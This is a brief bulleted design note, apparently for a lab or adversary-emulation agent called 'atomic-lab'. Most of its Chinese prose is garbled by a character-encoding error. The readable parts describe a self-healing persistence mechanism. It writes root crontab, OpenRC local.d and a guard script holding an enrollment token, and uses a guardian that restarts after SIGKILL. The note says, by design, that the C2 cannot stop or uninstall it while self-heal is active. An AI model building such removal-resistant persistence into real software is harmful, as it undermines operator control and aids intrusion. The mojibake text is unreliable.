- 闇€瑕?root 鎵嶈兘鍐?`/etc/local.d`銆乣/root`銆乣/var/spool/cron/crontabs/root`锛涢潪 root 鏃?`Ensure` 浼氳褰?`self-heal: incomplete` 閿欒浣嗕粛缁х画鐩戠潱瀛愯繘绋嬶紙姝ゆ椂鍙墿杩涚▼鍐呴噸鍚兘鍔涳級銆?- 渚濊禆 OpenRC `local` 鏈嶅姟锛堝紑鏈猴級涓?crond锛堣繍琛屾湡 guardian 琚潃鍚庣殑鍒嗛挓绾у厹搴曪級銆傚彧寮€ crond 涔熷彲宸ヤ綔锛屼絾寮€鏈洪鍒嗛挓鎵嶅惎鍔紱鍙紑 local 鍒?guardian 琚?SIGKILL 鍚庨渶绛夐噸鍚€俿ystemd 鍙戣鐗堟湭鑷姩瀹夎 unit锛堟湰瀹炵幇鎸?Alpine/OpenRC 璁捐锛宑rontab spool 鍚屾牱鍙 cronie 浣跨敤锛夈€?- 瀹夎鐨?`/root/atomic-agent-guard.sh` 鍚?enrollment token锛屾潈闄?0700锛沗/etc/local.d/*.start` 涓?crontab 鍙湁璺緞涓庢棩蹇楅噸瀹氬悜锛屼笉鍚瀵嗐€俫uardian/cmdline 涓粛鍙 token锛堜笌鏃㈡湁 agent 涓€鏍凤紝ps 鍙鍙傛暟锛夛紝瀹為獙鐜鍙帴鍙椼€?- `-uninstall` 鍙兘鐢辨湰鍦?CLI 鎵ц锛屼緷璧?`/run/atomic-lab/<name>.pid` 鐧昏锛涜嫢 guardian 琚?`SIGKILL` 鐣欎笅闄堟棫鐧昏锛屽嵏杞戒粛浼氬垹闄や笁浠跺涓庣櫥璁版枃浠躲€傝嫢杩愯涓疄渚嬫湭鐧昏锛堜緥濡傛棫鐗堟湰浜岃繘鍒讹級锛宍-uninstall` 涓嶄細鏉€瀹冿紝浣嗕細鍒犻櫎鏂囦欢锛岄渶浜哄伐 kill銆?- 鏃?`persist` 妯″潡鐨勫惎鍔ㄩ」锛坄/etc/cron.d/atomic-*`銆乣~/.profile`銆乣/etc/rc.local` 绛夛級涓嶇敱鏈嚜鎰堟ā鍧楃鐞嗭紱鍚敤 crond 鍚庡畠浠嫢鍚姩鏂颁簩杩涘埗浼氳鍗曞疄渚嬮攣鎷︽埅锛堥€€鍑虹爜 3锛夛紝浣嗗缓璁儴缃叉椂娓呯悊鏃ф潯鐩苟浠ヨ嚜鎰堝惎鍔ㄩ」涓哄敮涓€鏉ユ簮銆?- 杩滅▼ `persist_uninstall` 鍦?self-heal 婵€娲绘椂鏁翠綋琚嫆锛堝寘鎷潪鑷剤鐨勬棫鍚姩椤癸級锛涜繖鏄湁鎰忚璁★細C2 鏃犱换浣曞仠鐢?鍗歌浇寮€鍏炽€傞渶瑕佹竻鐞嗗叾浠栨寔涔呭寲鏃讹紝璇峰厛鍦ㄦ湰鍦扮敤 `-uninstall` 鍋滅敤鑷剤锛堟垨浣跨敤涓嶅惎鐢?self-heal 鐨?agent 瀹炰緥锛夈€?- 瓒呮椂/閫€閬块粯璁ゅ€硷細`HealInterval=30s`銆乣BackoffMin=1s`銆乣BackoffMax=30s`銆乣StableAfter=60s`銆乣StopGrace=5s`锛屽彲鍦?`internal/selfheal` 鐨?`GuardianConfig`/`SuperviseConfig` 璋冩暣锛汣LI 涓嶆毚闇茶繖浜涜皟鍙傞」锛堟祴璇曢€氳繃鍖?API 璁剧疆姣绾у€硷級銆?
